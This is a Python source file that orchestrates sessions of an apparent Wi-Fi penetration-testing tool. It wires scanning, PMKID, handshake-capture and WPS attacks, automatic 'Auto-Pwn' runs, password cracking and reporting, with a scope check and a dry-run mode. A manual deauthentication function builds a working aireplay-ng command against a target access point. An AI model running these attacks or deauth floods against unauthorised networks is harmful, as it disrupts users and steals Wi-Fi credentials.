"""Session orchestrator.

Wires HAL + runner + config + scope into an AttackContext and exposes both:
  * run()            - the Easy-mode full sweep (scan -> Auto-Pwn all -> crack -> report)
  * building blocks  - prepare/scan_once/attack_target/autopwn_target/crack_item/
                       generate_report/teardown, used by Pro mode for manual control

The engine is synchronous; the TUI drives these on a worker thread.
"""
from __future__ import annotations

from dataclasses import dataclass, field

from ..attacks.base import AttackContext
from ..attacks.handshake import HandshakeModule
from ..attacks.pmkid import PmkidModule
from ..attacks.preflight import PreflightReport, preflight
from ..attacks.scan import ScanModule
from ..attacks.wps import WpsModule
from ..config import Config, Scope
from ..core.autopwn import AutoPwn, AutoPwnOutcome, PolicyStep, default_policy, loot_from_result
from ..core.events import Event, EventBus, EventKind
from ..core.models import AttackResult, AttackType, LootItem, Target
from ..crack.crack import Cracker
from ..hal.base import Adapter, WirelessHAL
from ..loot.store import LootStore
from ..report.report import write_reports
from ..runner.base import Runner


@dataclass
class SessionSummary:
    targets: list[Target] = field(default_factory=list)
    in_scope: list[Target] = field(default_factory=list)
    loot: list[LootItem] = field(default_factory=list)
    report_json: str | None = None
    report_html: str | None = None
    preflight: PreflightReport | None = None


class Session:
    def __init__(self, hal: WirelessHAL, runner: Runner,
                 config: Config, scope: Scope,
                 events: EventBus | None = None) -> None:
        self.hal = hal
        self.runner = runner
        self.config = config
        self.scope = scope
        self.events = events or EventBus()
        self.config.ensure_workdir()
        self.loot = LootStore(self.config.workdir, self.events)

        self.adapter: Adapter | None = None
        self.targets: list[Target] = []
        self.policy: list[PolicyStep] = default_policy()      # editable (Pro)
        # named attack modules for manual per-target launches
        self.attacks = {
            "scan": ScanModule(),
            "pmkid": PmkidModule(),
            "handshake": HandshakeModule(),
            "wps": WpsModule(),
        }
        self._ctx: AttackContext | None = None
        self._pre: PreflightReport | None = None
        self._monitor_on = False

    # ------------------------------------------------------------------
    def select_adapter(self) -> Adapter | None:
        adapters = self.hal.list_adapters()
        if not adapters:
            self.events.log("no wireless adapter found")
            return None
        adapters.sort(key=lambda a: (a.supports_injection, a.supports_monitor),
                      reverse=True)
        self.adapter = adapters[0]
        a = self.adapter
        self.events.log(f"adapter {a.name} ({a.chipset or a.driver or '?'}) "
                        f"monitor={a.supports_monitor} injection={a.supports_injection} "
                        f"5GHz={a.supports_5ghz}")
        if not a.supports_injection:
            self.events.log("WARNING: injection not confirmed - attacks may fail")
        return a

    def _context(self) -> AttackContext:
        assert self.adapter is not None
        return AttackContext(self.hal, self.runner, self.adapter,
                             self.config, self.scope, self.events)

    # ---- building blocks (used by Pro mode and by run()) --------------
    def prepare(self) -> bool:
        """Select adapter, preflight, and enter monitor mode (idempotent)."""
        if self.adapter is None and self.select_adapter() is None:
            return False
        self._ctx = self._context()
        self._pre = preflight(self._ctx)
        if not self._pre.can_scan:
            self.events.log("cannot scan: airodump-ng missing")
            return False
        if not self._monitor_on:
            self.hal.start_monitor(self.adapter)
            self._monitor_on = True
        return True

    def inspect(self) -> bool:
        """Populate adapter + preflight WITHOUT entering monitor mode.

        Used by the web GUI at startup so the dashboard can show the adapter and
        tool status before any attack runs. Monitor mode is entered lazily by
        prepare() on the first real operation."""
        if self.adapter is None and self.select_adapter() is None:
            return False
        self._ctx = self._context()
        self._pre = preflight(self._ctx)
        return True

    @property
    def context(self) -> AttackContext | None:
        return self._ctx

    @property
    def preflight_report(self) -> PreflightReport | None:
        return self._pre

    def scan_once(self) -> list[Target]:
        assert self._ctx is not None, "call prepare() first"
        self.targets = self.attacks["scan"].discover(self._ctx)
        return self.targets

    def in_scope_targets(self) -> list[Target]:
        return self._filter(self.targets)

    def attack_target(self, target: Target, name: str) -> AttackResult | None:
        """Run a single named attack (pmkid/handshake/wps) on one target."""
        assert self._ctx is not None, "call prepare() first"
        if not self.scope.allows(target):
            self.events.log(f"blocked by scope: {target.essid or target.bssid}")
            return None
        attack = self.attacks.get(name)
        if attack is None:
            self.events.log(f"unknown attack: {name}")
            return None
        if not attack.available(self._ctx):
            self.events.log(f"{name} unavailable: missing {attack.missing_tools(self._ctx)}")
            return None
        result = attack.run(self._ctx, target)
        if result.success:
            loot = loot_from_result(result, target)
            if loot:
                self.loot.add(loot)
        return result

    def autopwn_target(self, target: Target) -> AutoPwnOutcome:
        """Run the (possibly edited) policy against one target."""
        assert self._ctx is not None, "call prepare() first"
        if not self.scope.allows(target):
            self.events.log(f"blocked by scope: {target.essid or target.bssid}")
            return AutoPwnOutcome(target=target, skipped="out of scope")
        outcome = AutoPwn(self._ctx, self.policy).run(target)
        for loot in outcome.loot:
            self.loot.add(loot)
        return outcome

    def manual_deauth(self, target: Target, bursts: int | None = None) -> AttackResult | None:
        """Pro-mode manual broadcast deauth against a target (no capture)."""
        assert self._ctx is not None, "call prepare() first"
        if not self.scope.allows(target):
            self.events.log(f"blocked by scope: {target.essid or target.bssid}")
            return None
        if self._ctx.runner.which("aireplay-ng") is None:
            self.events.log("deauth unavailable: aireplay-ng missing")
            return None
        if target.channel is not None:
            self.hal.set_channel(self.adapter, target.channel)
        n = bursts if bursts is not None else self.config.deauth_bursts
        self.events.emit(Event(EventKind.ATTACK_STARTED,
                               f"deauth x{n} -> {target.essid or target.bssid}"))
        if self.config.dry_run:
            return AttackResult(AttackType.HANDSHAKE, target.bssid, False,
                                detail="dry-run: would deauth")
        cmd = ["aireplay-ng", "--deauth", str(n), "-a", target.bssid,
               self._ctx.adapter.iface]
        res = self._ctx.runner.run(cmd, timeout=15)
        self.events.emit(Event(EventKind.ATTACK_FINISHED, "deauth sent"))
        return AttackResult(AttackType.HANDSHAKE, target.bssid, res.ok,
                            detail="manual deauth")

    def crack_item(self, item: LootItem, wordlist: str | None = None) -> str | None:
        return Cracker(self.runner, self.config, self.events).crack(
            item, self.loot, wordlist=wordlist)

    def available_wordlists(self) -> list[str]:
        """Discovered individual wordlists (curated -> USB -> persistence)."""
        from ..crack.wordlists import discover_wordlists
        return discover_wordlists(self.config.wordlist_dirs)

    def generate_report(self) -> tuple[str, str]:
        return write_reports(self.config.workdir, self.targets, self.loot.items())

    def teardown(self) -> None:
        if self._monitor_on and self.adapter is not None:
            self.hal.stop_monitor(self.adapter)
            self._monitor_on = False

    # ------------------------------------------------------------------
    def run(self) -> SessionSummary:
        """Easy-mode full sweep over every in-scope target."""
        summary = SessionSummary()
        if not self.prepare():
            return summary
        summary.preflight = self._pre

        self.events.log(f"scope: {self.scope.describe()}")
        if self.config.dry_run:
            self.events.log("DRY-RUN: no packets will be transmitted")

        try:
            summary.targets = self.scan_once()
            summary.in_scope = self.in_scope_targets()
            self.events.log(
                f"{len(summary.in_scope)}/{len(summary.targets)} target(s) in scope")
            for target in summary.in_scope:
                self.autopwn_target(target)
        finally:
            self.teardown()

        if self.config.auto_crack and self.loot.pending():
            Cracker(self.runner, self.config, self.events).crack_all(self.loot)

        summary.loot = self.loot.items()
        summary.report_json, summary.report_html = self.generate_report()
        self.events.emit(Event(EventKind.LOG, f"report: {summary.report_html}"))
        return summary

    # ------------------------------------------------------------------
    def _filter(self, targets: list[Target]) -> list[Target]:
        kept: list[Target] = []
        for t in targets:
            if not self.scope.allows(t):
                continue
            if t.signal is not None and t.signal < self.config.min_signal:
                self.events.log(f"skip {t.essid or t.bssid}: weak ({t.signal}dBm)")
                continue
            kept.append(t)
        return kept
